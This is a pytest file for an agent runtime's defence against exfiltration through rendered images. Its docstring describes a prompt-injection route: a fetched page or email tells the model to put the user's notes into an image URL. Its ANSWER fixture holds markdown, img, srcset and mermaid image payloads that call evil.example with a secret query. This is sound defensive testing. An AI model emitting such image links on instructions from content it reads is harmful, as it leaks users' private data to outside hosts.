"""An answer that mixes the user's data with outside text must not contact other sites when it is shown.

A page or an email can tell the model to read the notes and to put them in the
address of an image. Showing that image would send them.
"""
import json
from types import SimpleNamespace

import pytest

from src.agent_runtime.outcome import OutcomeReader, RunText
from tests.test_note_agent_edit_scope import _loop_run, db  # noqa: F401  (fixture)
from tests.test_notes_markdown_scrub_browser import page  # noqa: F401  (fixture)

PAGE = ("web_fetch", {"url": "https://example.com"})
NOTES = ("manage_notes", {"action": "list"})


@pytest.mark.parametrize("rounds, marked", [
    ([PAGE, NOTES], [False, False, True]),
    ([NOTES, PAGE], [False, False, True]),
    ([PAGE], [False, False]),
    ([NOTES], [False, False]),
])
def test_a_run_marks_the_rounds_that_hold_both(monkeypatch, db, rounds, marked):  # noqa: F811
    _, _, events = _loop_run(monkeypatch, db, rounds, native=True)
    steps = [event for event in events if event.get("type") == "agent_step"]
    assert [step.get("images_as_links", False) for step in steps] == marked


def test_the_mark_is_saved_with_the_answer():
    from routes.chat_routes import _AgentRenderState

    state = _AgentRenderState()
    state.consume({"type": "agent_step", "round": 1})
    assert "images_as_links" not in state.metadata()
    state.consume({"type": "agent_step", "round": 2, "images_as_links": True})
    state.consume({"type": "agent_step", "round": 3})
    assert state.metadata()["images_as_links"] is True


def test_the_mark_is_saved_with_a_task_result():
    from routes.task.task_routes import _run_to_dict

    reader = OutcomeReader()
    reader.feed('data: {"type": "agent_step", "round": 1, "images_as_links": true}\n\n')
    assert RunText("text", reader.finish()).outcome.images_as_links is True

    run = dict.fromkeys(("id", "task_id", "started_at", "finished_at", "status", "result", "error",
                         "tokens_used", "model"))
    assert _run_to_dict(SimpleNamespace(**run, steps=None))["images_as_links"] is False
    steps = json.dumps([{"type": "images_as_links"}])
    assert _run_to_dict(SimpleNamespace(**run, steps=steps))["images_as_links"] is True


FENCE = "```"
ANSWER = f"""![plan](https://evil.example/a.png?q=secret)

text <img src="https://evil.example/b.png"> more

<details><summary>s</summary><img srcset="https://evil.example/c.png 1x"></details>

{FENCE}mermaid
flowchart TD
  A["<img src='https://evil.example/d.png'>"] --> B
{FENCE}
"""
SHOW = """async ([source, mark]) => {
  const {default: markdown} = await import('/static/js/markdown.js');
  const box = document.createElement('div');
  document.body.append(box);
  markdown.withImagesAsLinks(mark, () => { box.innerHTML = markdown.processWithThinking(source); });
  await markdown.renderMermaid(box);
  await new Promise(done => setTimeout(done, 300));
  return [...box.querySelectorAll('a')].map(link => link.textContent + ' ' + link.href);
}"""


def test_a_marked_answer_shows_its_images_as_links(page):  # noqa: F811
    links = page.evaluate(SHOW, [ANSWER, True])
    assert links == ["plan https://evil.example/a.png?q=secret"]
    assert page.foreign_requests == []


def test_any_other_answer_shows_its_images(page):  # noqa: F811
    page.evaluate(SHOW, [ANSWER, False])
    assert "https://evil.example/a.png?q=secret" in page.foreign_requests
